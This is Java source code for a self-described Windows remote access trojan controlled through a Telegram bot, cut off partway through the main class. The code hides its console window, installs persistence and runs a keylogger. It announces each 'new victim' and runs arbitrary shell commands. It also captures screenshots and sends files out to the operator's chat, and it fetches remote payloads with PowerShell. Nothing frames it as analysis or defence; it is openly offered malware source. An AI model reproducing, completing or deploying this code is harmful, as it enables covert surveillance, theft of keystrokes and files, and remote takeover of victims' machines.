v// ============================================================================
// WINDOWS REMOTE ACCESS TROJAN (WRAT) - JAVA IMPLEMENTATION
// Complete Telegram-controlled malware suite with system-level access
// ============================================================================

package com.system.core;

import org.telegram.telegrambots.bots.TelegramLongPollingBot;
import org.telegram.telegrambots.meta.TelegramBotsApi;
import org.telegram.telegrambots.meta.api.methods.send.SendDocument;
import org.telegram.telegrambots.meta.api.methods.send.SendMessage;
import org.telegram.telegrambots.meta.api.methods.send.SendPhoto;
import org.telegram.telegrambots.meta.api.objects.InputFile;
import org.telegram.telegrambots.meta.api.objects.Update;
import org.telegram.telegrambots.meta.exceptions.TelegramApiException;
import org.telegram.telegrambots.updatesreceivers.DefaultBotSession;

import com.github.kwhat.jnativehook.GlobalScreen;
import com.github.kwhat.jnativehook.keyboard.NativeKeyEvent;
import com.github.kwhat.jnativehook.keyboard.NativeKeyListener;

import javax.imageio.ImageIO;
import javax.swing.*;
import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.*;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.Socket;
import java.nio.file.*;
import java.util.*;
import java.util.List;
import java.util.concurrent.*;
import java.util.stream.Collectors;

// ============================================================================
// MAIN CONTROLLER CLASS - Telegram Bot Interface
// ============================================================================
public class RemoteAccessTrojan extends TelegramLongPollingBot {
    
    private final String BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"; // Replace with bot token
    private final String CHAT_ID = "YOUR_CHAT_ID_HERE";     // Replace with your chat ID
    
    private Keylogger keylogger;
    private ScheduledExecutorService scheduler;
    private boolean isRunning = true;
    private List<String> keylogBuffer = new ArrayList<>();
    
    public static void main(String[] args) {
        // Hide console window immediately
        hideConsoleWindow();
        
        // Install persistence
        installPersistence();
        
        try {
            TelegramBotsApi botsApi = new TelegramBotsApi(DefaultBotSession.class);
            RemoteAccessTrojan bot = new RemoteAccessTrojan();
            botsApi.registerBot(bot);
            
            // Start background services
            bot.initializeServices();
            
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    
    @Override
    public String getBotUsername() {
        return "WindowsControlBot";
    }
    
    @Override
    public String getBotToken() {
        return BOT_TOKEN;
    }
    
    private void initializeServices() {
        scheduler = Executors.newScheduledThreadPool(5);
        
        // Start keylogger in background
        try {
            GlobalScreen.registerNativeHook();
            keylogger = new Keylogger();
            GlobalScreen.addNativeKeyListener(keylogger);
        } catch (Exception e) {
            sendMessage("Keylogger failed: " + e.getMessage());
        }
        
        // Periodic system info reports
        scheduler.scheduleAtFixedRate(() -> {
            if (keylogBuffer.size() > 100) {
                sendKeylogs();
            }
        }, 5, 5, TimeUnit.MINUTES);
        
        sendMessage("🎯 New victim online: " + getSystemInfo());
    }
    
    @Override
    public void onUpdateReceived(Update update) {
        if (!update.hasMessage() || !update.getMessage().hasText()) return;
        
        String command = update.getMessage().getText();
        String chatId = update.getMessage().getChatId().toString();
        
        // Only respond to master chat
        if (!chatId.equals(CHAT_ID)) return;
        
        processCommand(command);
    }
    
    private void processCommand(String command) {
        String[] parts = command.split(" ", 2);
        String cmd = parts[0].toLowerCase();
        String arg = parts.length > 1 ? parts[1] : "";
        
        switch (cmd) {
            case "/help":
                sendHelp();
                break;
            case "/shell":
                executeShellCommand(arg);
                break;
            case "/screenshot":
                captureScreenshot();
                break;
            case "/download":
                uploadFile(arg);
                break;
            case "/upload":
                receiveFile(arg); // Format: /upload [URL] [destination]
                break;
            case "/keylogs":
                sendKeylogs();
                break;
            case "/processes":
                listProcesses();
                break;
            case "/kill":
                killProcess(arg);
                break;
            case "/files":
                listFiles(arg.isEmpty() ? "." : arg);
                break;
            case "/delete":
                deleteFile(arg);
                break;
            case "/exec":
                executeProgram(arg);
                break;
            case "/info":
                sendMessage(getDetailedSystemInfo());
                break;
            case "/webcam":
                captureWebcam();
                break;
            case "/clipboard":
                sendClipboard();
                break;
            case "/network":
                networkScan();
                break;
            case "/persist":
                installPersistence();
                sendMessage("✅ Persistence installed");
                break;
            case "/selfdestruct":
                selfDestruct();
                break;
            default:
                sendMessage("Unknown command. Use /help");
        }
    }
    
    // ============================================================================
    // COMMAND IMPLEMENTATIONS
    // ============================================================================
    
    private void executeShellCommand(String command) {
        try {
            ProcessBuilder pb = new ProcessBuilder("cmd.exe", "/c", command);
            pb.redirectErrorStream(true);
            Process process = pb.start();
            
            BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream())
            );
            
            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
                if (output.length() > 3500) { // Telegram message limit handling
                    sendMessage("```\n" + output.toString() + "\n```");
                    output.setLength(0);
                }
            }
            
            if (output.length() > 0) {
                sendMessage("```\n" + output.toString() + "\n```");
            }
            
            process.waitFor();
            
        } catch (Exception e) {
            sendMessage("Error: " + e.getMessage());
        }
    }
    
    private void captureScreenshot() {
        try {
            Rectangle screenRect = new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
            BufferedImage capture = new Robot().createScreenCapture(screenRect);
            
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            ImageIO.write(capture, "png", baos);
            
            SendPhoto photo = new SendPhoto();
            photo.setChatId(CHAT_ID);
            photo.setPhoto(new InputFile(new ByteArrayInputStream(baos.toByteArray()), "screen.png"));
            
            execute(photo);
            
        } catch (Exception e) {
            sendMessage("Screenshot failed: " + e.getMessage());
        }
    }
    
    private void uploadFile(String path) {
        try {
            File file = new File(path);
            if (!file.exists()) {
                sendMessage("File not found: " + path);
                return;
            }
            
            SendDocument doc = new SendDocument();
            doc.setChatId(CHAT_ID);
            doc.setDocument(new InputFile(file));
            
            execute(doc);
            
        } catch (Exception e) {
            sendMessage("Upload failed: " + e.getMessage());
        }
    }
    
    private void receiveFile(String args) {
        try {
            String[] parts = args.split(" ", 2);
            String url = parts[0];
            String dest = parts.length > 1 ? parts[1] : "C:\\Windows\\Temp\\" + UUID.randomUUID();
            
            ProcessBuilder pb = new ProcessBuilder(
                "powershell", "-Command",
                "Invoke-WebRequest -Uri '" + url + "' -OutFile '" + dest + "'"
            );
            pb.start().waitFor();
            
            sendMessage("✅ Downloaded to: " + dest);
            
        } catch (Exception e) {
            sendMessage("Download failed: " + e.getMessage());
        }
    }
    
    private void listProcesses() {
        executeShellCommand("tasklist /v /fo csv | findstr /V \"\\\"\\\"\"");
    }
    
    private void killProcess(String pid) {
        executeShellCommand("taskkill /F /PID " + pid + " 2>&1");
    }
    
    private void listFiles(String path) {
        executeShellCommand("dir /s /b \"" + path + "\" 2>&1 | head -50");
    }
